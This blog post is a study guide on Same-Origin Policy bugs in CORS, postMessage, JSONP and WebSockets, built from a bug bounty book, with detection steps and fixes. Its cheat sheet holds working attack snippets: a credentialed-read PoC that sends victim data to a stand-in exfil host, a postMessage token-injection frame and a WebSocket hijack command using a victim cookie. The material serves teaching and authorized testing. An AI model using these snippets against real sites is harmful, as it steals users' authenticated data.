---
mermaid: true
title: "Bug Bounty Bootcamp: Part 19 - Same-Origin Policy Vulnerabilities"
date: 2027-01-02 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, same-origin-policy, cors, postmessage, web-security, sop, vickie-li]
description: "When the browser's wall between sites cracks. A study guide built from Chapter 19 of Vickie Li's Bug Bounty Bootcamp: what the Same-Origin Policy is and why it matters, how it's relaxed (CORS, document.domain, postMessage, JSONP, WebSockets), how each relaxation goes wrong — origin-reflection CORS, null-origin trust, missing postMessage origin checks — how to find and prove credentialed cross-origin reads, and how to fix them. Expanded with diagrams and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-19-cover.png
  alt: "Bug Bounty Bootcamp Part 19 - Same-Origin Policy Vulnerabilities"
series: "Bug Bounty Bootcamp"
toc: true
---

The **Same-Origin Policy (SOP)** is the browser rule that keeps `evil.com` from reading your `bank.com` data. But sites legitimately need to talk across origins, so there are sanctioned ways to relax SOP — **CORS**, `postMessage`, `document.domain`, JSONP, WebSockets. Each relaxation, done wrong, reopens exactly the hole SOP closed: a credentialed cross-origin read, a hijacked message channel, a trusted callback that leaks data. This part explains SOP, how each relaxation mechanism fails, how to find and *prove* these bugs, and how to configure them safely.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- The **Same-Origin Policy** restricts how a document/script from one **origin** (scheme + host + port) can interact with resources from another.
- SOP is relaxed deliberately by **CORS**, **`postMessage`**, **`document.domain`**, **JSONP**, and **WebSockets** — each a potential hole if misconfigured.
- **CORS misconfigurations** are the headline bug: reflecting arbitrary `Origin` *with credentials*, trusting `null`, or weak subdomain-regex matching → attacker reads authenticated data.
- A valid CORS finding needs a **credentialed cross-origin read of sensitive data, proven in a browser** — header inspection alone isn't enough.
- **`postMessage`** bugs come from missing/weak **origin checks** on the receiver (and overly broad target origins on the sender).
- **JSONP** endpoints can leak data cross-origin; **WebSockets** need their own origin validation (CSWSH).
- Fixes: strict origin allowlists, never reflect-with-credentials, validate `postMessage` origins, avoid JSONP, and validate WebSocket origins.

---

## What is the Same-Origin Policy?

Two URLs share an **origin** only if their **scheme, host, and port** all match. SOP says scripts can freely interact within their own origin but are restricted from reading another origin's responses, DOM, cookies, and storage. It's the foundation that makes it safe to be logged into your bank in one tab and browse the web in another.

```mermaid
flowchart TD
    O["Origin = scheme + host + port"] --> SAME["Same origin: full access"]
    O --> CROSS["Cross origin: restricted"]
    CROSS --> SEND["May SEND requests (with cookies)"]
    CROSS --> READ["May NOT read the response<br/>(unless CORS allows)"]
```

> **SOP blocks the *read*, not the *send*.** A cross-origin page can cause a request to be sent (that's why CSRF exists), but it normally can't *read the response*. CORS is the mechanism that selectively permits reads — and misconfiguring it is what hands the response to an attacker.
{: .prompt-info }

---

## How is SOP relaxed — and where does each go wrong?

```mermaid
flowchart LR
    SOP["Same-Origin Policy"] --> CORS["CORS<br/>(cross-origin reads via headers)"]
    SOP --> PM["postMessage<br/>(cross-window messaging)"]
    SOP --> DD["document.domain<br/>(relax to parent domain)"]
    SOP --> JSONP["JSONP<br/>(callback script include)"]
    SOP --> WS["WebSockets<br/>(cross-origin by design)"]
    CORS --> C1["Reflect Origin + credentials; null trust"]
    PM --> P1["Missing/weak origin check"]
    DD --> D1["Sibling-subdomain trust abuse"]
    JSONP --> J1["Data leaked to any embedding page"]
    WS --> W1["No origin validation (CSWSH)"]
```

---

## CORS misconfigurations (the big one)

CORS uses response headers — `Access-Control-Allow-Origin` (ACAO) and `Access-Control-Allow-Credentials` (ACAC) — to tell the browser whether a cross-origin script may read a response. The dangerous combinations:

| Misconfiguration | Why it's exploitable |
| --- | --- |
| **Reflects the request `Origin`** into ACAO **and** `ACAC: true` | Any attacker origin can make the victim's browser send a credentialed request and read the response |
| **`ACAO: null` trusted** | `null` origin is reachable from sandboxed iframes/`data:` URLs an attacker controls |
| **Weak subdomain regex** (`^https://.*example.com`) | Matches `example.com.evil.com` or an attacker-controlled subdomain |
| **ACAO: `*`** with credentials | Browsers forbid `*` + credentials, but misimplementations reflect instead, reintroducing the risk |

```mermaid
flowchart LR
    E["Attacker page (evil.com)"] --> FETCH["fetch(bank.com/api, credentials:'include')"]
    FETCH --> SRV["bank.com reflects Origin: evil.com<br/>+ Allow-Credentials: true"]
    SRV --> READ["evil.com script READS victim's private data"]
    READ --> EXFIL["Exfiltrate to attacker"]
```

> **Prove the read in a real browser.** A response that reflects your `Origin` with `Allow-Credentials: true` is only a finding if a cross-origin script can actually read *sensitive, authenticated* data. Host a PoC page that `fetch`es the endpoint with `credentials:'include'` from your origin and shows the victim's data in your page — then you have impact, not just a header observation.
{: .prompt-warning }

---

## postMessage, JSONP, document.domain, WebSockets

- **`postMessage`** — the cross-window messaging API. Receivers must check `event.origin` before trusting a message; a missing or loose check (`indexOf`, `startsWith`, no check) lets an attacker's frame send messages the page acts on — leading to DOM XSS, token theft, or state changes. Senders should also target a specific origin, not `*`, so they don't leak data to a hostile frame.
- **JSONP** — a legacy cross-origin data technique where the server wraps JSON in an attacker-named callback function and returns it as a *script*. Any page can include that script and read the data — so a JSONP endpoint serving sensitive, authenticated data is effectively an intentional cross-origin leak.
- **`document.domain`** — setting it relaxes SOP to a shared parent domain, so a compromised or attacker-influenced **sibling subdomain** can script a sensitive page. Browsers are deprecating this; where used, it widens trust dangerously.
- **WebSockets** — not covered by SOP the same way; a server that doesn't validate the `Origin` of a WebSocket handshake is open to **Cross-Site WebSocket Hijacking (CSWSH)**, letting an attacker's page open an authenticated socket and read/send data.

```mermaid
flowchart TD
    PM["postMessage receiver"] --> CHK{"Validates event.origin?"}
    CHK -->|"No / weak"| BUG["Attacker frame injects messages"]
    CHK -->|"Strict"| OK["Safe"]
    WS2["WebSocket handshake"] --> OCHK{"Validates Origin?"}
    OCHK -->|"No"| CSWSH["Cross-Site WebSocket Hijacking"]
```

---

## How do you find and prove these bugs?

1. **CORS** — for each API that returns sensitive data, send requests with a crafted `Origin` (your domain, `null`, `sub.target.com.evil.com`) and inspect `ACAO`/`ACAC`. If it reflects your origin with credentials, build a browser PoC that reads the data.
2. **`postMessage`** — read the JS for `addEventListener('message', ...)` handlers; check whether they validate `event.origin` and what they do with the data (sink?). Test by sending messages from your own frame.
3. **JSONP** — look for endpoints with a `callback`/`jsonp` parameter returning `callback(...)`; see if they expose authenticated data.
4. **WebSockets** — replay the WS handshake with a foreign `Origin`; if it's accepted and authenticated, that's CSWSH.

> **Header-only reports get rejected.** For every mechanism here, the finding is *demonstrated cross-origin access to something sensitive*, proven in a browser PoC — a reflected origin, an unchecked message handler, or a JSONP leak that actually yields private data. Show the data crossing the boundary.
{: .prompt-tip }

---

## How are these configured safely?

```mermaid
flowchart TD
    CORS2["CORS"] --> CA["Strict origin allowlist;<br/>never reflect arbitrary Origin with credentials;<br/>never trust null"]
    PM2["postMessage"] --> PA["Validate event.origin == exact expected;<br/>target specific origin when sending"]
    JSONP2["JSONP"] --> JA["Avoid JSONP; use CORS with an allowlist instead"]
    WS3["WebSockets"] --> WA["Validate Origin on handshake + CSRF token"]
    DD2["document.domain"] --> DA["Avoid; isolate subdomains"]
```

- **CORS** — maintain a strict **allowlist** of trusted origins; echo an origin only if it's on the list, and only pair credentials with specific, trusted origins. Never reflect arbitrary origins, never trust `null`, and avoid loose regexes.
- **`postMessage`** — on receive, compare `event.origin` to the exact expected origin; on send, specify the precise target origin rather than `*`.
- **JSONP** — avoid it; use CORS with an allowlist for cross-origin data needs.
- **WebSockets** — validate the `Origin` header during the handshake and use CSRF tokens for authenticated sockets.
- **`document.domain`** — don't rely on it; keep subdomains isolated.

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **Burp Repeater** | Send crafted `Origin` headers; read `ACAO`/`ACAC` |
| **CORScanner / Corsy** | Automated CORS-misconfig detection across many hosts |
| **A browser PoC page** | The proof — a real credentialed cross-origin read |
| **DevTools (Console/Network)** | Confirm the `fetch` actually returns data |
| **postMessage-tracker / DOM Invader** | Find and watch `message` handlers |
| **ws / wscat / Burp** | Replay WebSocket handshakes with a foreign `Origin` (CSWSH) |

```mermaid
flowchart LR
    API["Sensitive authenticated endpoint"] --> O["Send Origin: evil.com / null / sub.target.com.evil"]
    O --> H{"ACAO reflects + ACAC: true?"}
    H -->|"Yes"| POC["Browser PoC: fetch(credentials:'include')"]
    H -->|"No"| REGEX["Try suffix/prefix/regex bypass"]
    REGEX --> O
    POC --> DATA{"Reads victim data?"}
    DATA -->|"Yes"| CRIT["Valid, impactful CORS finding"]
```

> **A header is a lead; a browser read is the finding.** CORScanner/Corsy flag reflected origins fast, but always finish with a hosted PoC that actually `fetch`es the endpoint `credentials:'include'` and renders the victim's data — that's what gets the report accepted.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

Probe CORS from the command line:

```bash
# reflected-origin + credentials check
curl -s -I https://target/api/me -H 'Origin: https://evil.com' | \
  grep -i 'access-control-allow-'
# look for: Access-Control-Allow-Origin: https://evil.com  +  Allow-Credentials: true

# try the null origin and a suffix-match bypass
curl -sI https://target/api/me -H 'Origin: null' | grep -i allow-origin
curl -sI https://target/api/me -H 'Origin: https://target.com.evil.com' | grep -i allow-origin

# automated
python3 CORScanner.py -u https://target -d          # or: corsy -u https://target
```

Browser PoC — credentialed cross-origin read (host on your origin):

```html
<script>
fetch('https://target/api/me', {credentials:'include'})
  .then(r=>r.text())
  .then(d=>{ new Image().src='https://your.collab/exfil?d='+encodeURIComponent(d);
             document.body.innerText=d; });
</script>
```

Vulnerable `postMessage` test (send to a handler that doesn't check `event.origin`):

```html
<iframe src="https://target/widget" id="f"></iframe>
<script>
  f.onload = () => f.contentWindow.postMessage(
    JSON.stringify({type:'setToken', value:'<attacker-controlled>'}), '*');
</script>
```

CSWSH — replay the handshake with a foreign Origin:

```bash
wscat -c 'wss://target/socket' -H 'Origin: https://evil.com' -H 'Cookie: session=<victim>'
# if it connects authenticated, a page on evil.com can open the same socket
```

---

## Good Practice and Common Pitfalls

- **Target endpoints that return *sensitive, authenticated* data** — CORS on a public, unauthenticated endpoint is usually not impactful.
- **Always test `null` and malformed/suffix origins**, not just your plain domain.
- **Build a browser PoC** for CORS and `postMessage` — header inspection alone won't be accepted.
- **Read the JS for message handlers and their sinks** — the severity is in what the handler *does* with the message.
- **Don't forget WebSockets** — CSWSH is easy to miss because it's outside the usual CORS mindset.
- **Watch `ACAC: true`** — it's the ingredient that turns a reflected origin into a real credentialed read.

---

## Hands-On Practice

- Complete PortSwigger Academy **CORS** labs (origin reflection with credentials, trusted null origin, subdomain trust).
- Build a PoC page that reads a victim's data from a mis-CORS'd endpoint using `fetch(..., {credentials:'include'})`.
- Find a `postMessage` handler without an origin check in a test app and send it a crafted message from your own page.
- Identify a **JSONP** endpoint and demonstrate reading its data by including it as a script from another origin.
- Replay a WebSocket handshake with a foreign `Origin` to test for **CSWSH**, then add server-side origin validation and confirm it's blocked.

---

## Frequently Asked Questions

**What is an "origin," and what does the Same-Origin Policy actually block?**  
An origin is the combination of scheme, host, and port; two URLs are same-origin only if all three match. The Same-Origin Policy lets scripts interact freely within their own origin but restricts cross-origin access to responses, the DOM, cookies, and storage. Crucially, SOP blocks a cross-origin script from *reading* another origin's response — it does not block the request from being *sent* (which is why CSRF exists). CORS is the controlled way to permit specific cross-origin reads.

**Why is reflecting the `Origin` header with `Allow-Credentials: true` dangerous?**  
Because it tells the browser that *any* origin — including an attacker's — is allowed to read the response, and `Allow-Credentials: true` means the request carries the victim's cookies. Together they let a page on `evil.com` make the victim's browser send an authenticated request to the target and then read the private response, which the attacker exfiltrates. Browsers forbid the wildcard `*` with credentials, so applications that dynamically reflect the request origin recreate exactly the risk the wildcard rule was meant to prevent.

**How do I prove a CORS bug rather than just flagging a header?**  
Build a browser proof of concept hosted on your own origin that calls the target endpoint with `fetch(url, {credentials:'include'})` and then displays the returned sensitive, authenticated data inside your page. If your page can read the victim's private data cross-origin, you've demonstrated impact. Reports that only note "the server reflects my Origin" without showing an actual cross-origin read of sensitive data are routinely rejected, because the configuration might be harmless for the specific endpoint.

**What makes a `postMessage` handler vulnerable?**  
A receiver registered with `addEventListener('message', ...)` that doesn't verify `event.origin` — or verifies it weakly with `indexOf`/`startsWith` — will act on messages from any window, including an attacker's frame. The severity depends on what the handler does with the message data: writing it to a dangerous DOM sink yields XSS, using it to change state is a logic/CSRF-like issue, and echoing secrets can leak tokens. On the sending side, posting with a `*` target origin can leak data to a hostile frame.

**How should cross-origin communication be configured safely?**  
For CORS, keep a strict allowlist of trusted origins and only echo an origin that's on it, pairing credentials only with specific trusted origins — never reflect arbitrary origins, trust `null`, or use loose regexes. For `postMessage`, validate `event.origin` against the exact expected value on receive and target a specific origin on send. Avoid JSONP in favor of allowlisted CORS, validate the `Origin` header on WebSocket handshakes (and add CSRF tokens), and avoid relying on `document.domain`, keeping subdomains isolated instead.

---

## Related

- **[Part 18: Remote Code Execution](/posts/bug-bounty-bootcamp-part-18-remote-code-execution/)** — the previous part.
- **[Part 9: Cross-Site Request Forgery](/posts/bug-bounty-bootcamp-part-9-cross-site-request-forgery-csrf/)** — the attack SOP permits by sending-but-not-reading, and the CSWSH cousin.
- **[Part 20: Single-Sign-On Security](/posts/bug-bounty-bootcamp-part-20-single-sign-on-security/)** — where origins, redirects, and cross-domain trust combine in auth flows.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — CORS bypass](https://book.hacktricks.xyz/pentesting-web/cors-bypass) — reflection, null, regex and postMessage.
* [PortSwigger research — Exploiting CORS misconfigurations](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
* [PortSwigger — CORS & WebSocket labs](https://portswigger.net/web-security/all-labs) — practice credentialed reads and CSWSH.
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed CORS and postMessage reports.
* [MDN — Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy) · [CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS) · [postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage)
* [OWASP — HTML5 Security Cheat Sheet (CORS, postMessage)](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html)
* [PortSwigger — CORS](https://portswigger.net/web-security/cors) · [WebSocket hijacking (CSWSH)](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking)
* [CWE-942: Permissive Cross-domain Policy with Untrusted Domains](https://cwe.mitre.org/data/definitions/942.html)

---

Relaxed-origin bugs break trust *between sites*. The next part looks at the systems that deliberately move trust between sites: **Single-Sign-On Security** — OAuth, SAML, and the ways delegated authentication is subverted into account takeover.
